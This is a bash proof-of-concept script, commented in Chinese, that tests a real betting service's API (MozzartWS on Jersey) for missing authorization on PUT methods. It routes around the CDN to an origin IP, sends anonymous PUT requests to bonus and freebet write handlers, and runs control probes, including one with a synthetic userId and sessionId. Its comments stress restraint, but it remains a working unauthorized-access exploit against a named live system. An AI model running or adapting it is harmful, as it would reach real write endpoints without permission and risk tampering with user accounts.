#!/usr/bin/env bash
# MozzartWS（Jersey 2.43）PUT 方法级鉴权漏配 —— 匿名写处理器可达性验证
# 用法: bash mozzartws_put_method_authz_gap.sh <API_HOST> <ORIGIN_IP>
# 例:   bash mozzartws_put_method_authz_gap.sh api.mozzartbet.com 37.77.169.11
# 说明: 全程零凭据；只用合成标识；只证明"可达写处理链"，不做副作用读回。
set -u
HOST=${1:?usage: $0 <API_HOST> <ORIGIN_IP>}
IP=${2:?usage: $0 <API_HOST> <ORIGIN_IP>}
CTX=${CTX:-/MozzartWS}          # 不命中时改 /MozzartWS-<租户简码>
BASE="https://$HOST$CTX/external.json"
C=(curl -sk --noproxy '*' --resolve "$HOST:443:$IP")
HDR=(-H 'Content-Type: application/json')

hit=0; miss=0
probe(){ # probe <label> <expect> <curl args...>
  local label=$1 expect=$2 url=$3; shift 3
  local out body code
  out=$("${C[@]}" "$@" -o /tmp/.pbg.$$ -w '%{http_code} %{size_download}' "$url")
  body=$(cat /tmp/.pbg.$$ 2>/dev/null); rm -f /tmp/.pbg.$$
  code=${out%% *}
  if [ "$code" = "$expect" ]; then
    hit=$((hit+1)); echo "[+] $label  -> $out  $(printf '%.60s' "$body")"
  else
    miss=$((miss+1)); echo "[-] $label  -> $out (expect $expect)  $(printf '%.60s' "$body")"
  fi
}

echo "[*] host=$HOST ip=$IP ctx=$CTX"

echo "--- A. 资源/方法存在性（匿名 WADL） ---"
wadl=$("${C[@]}" -X OPTIONS "$BASE/bonus-info" 2>/dev/null)
printf '%s' "$wadl" | grep -q 'name="PUT"' && echo "[+] WADL 含 PUT 方法" || echo "[-] WADL 无 PUT（context/路径可能不对）"
printf '%s' "$wadl" | grep -oE '<method id="[^"]+" name="(PUT|POST)"' | sort -u

echo "--- B. 匿名 PUT 写处理器 ---"
probe "PUT bonus-info (updatePlayerBonusInfo)"            200 "$BASE/bonus-info"            -X PUT "${HDR[@]}" --data '{}'
probe "PUT freebet-bonus-info (updateFreeBetBonusInfo)"   200 "$BASE/freebet-bonus-info"   -X PUT "${HDR[@]}" --data '{}'
probe "PUT all-bonus-info (allBonusInfo, 已过鉴权后 500)"  500 "$BASE/all-bonus-info"        -X PUT "${HDR[@]}" --data '{}'

echo "--- C. 对照组（缺一条结论不成立） ---"
probe "POST freebet-bonus-info 应 401"                    401 "$BASE/freebet-bonus-info"   -X POST "${HDR[@]}" --data '{}'
probe "PUT favourite-competitions-for-user 应 401"        401 "$BASE/favourite-competitions-for-user" -X PUT "${HDR[@]}" --data '{}'
probe "随机路径 应 404"                                    404 "https://$HOST$CTX/zzq9f3a2c-nope"
probe "畸形体 应 500（已进反序列化层）"                     500 "$BASE/bonus-info"            -X PUT "${HDR[@]}" --data '{'
probe "错 Content-Type 应 500"                             500 "$BASE/bonus-info"            -X PUT -H 'Content-Type: text/plain' --data 'x'

echo "--- D. 处理器未先校验身份/对象（合成体，不碰真实用户） ---"
probe "PUT freebet-bonus-info 合成 userId/sessionId"       200 "$BASE/freebet-bonus-info"   -X PUT "${HDR[@]}" \
      --data '{"userId":-99999,"sessionId":"zzq9f3a2c-artex-nonexistent","extendSession":false}'

echo "[=] 符合预期 $hit 条 / 不符 $miss 条"
echo "[=] 成立判据: 匿名 PUT 200+短业务串(OK/true) 且 同资源 POST 401 且 随机路径 404 且 WADL 有 name=\"PUT\""
echo "[!] 只写\"匿名非预期可达写处理链\"；不写\"已改写真实 bonus\"（未做副作用读回）"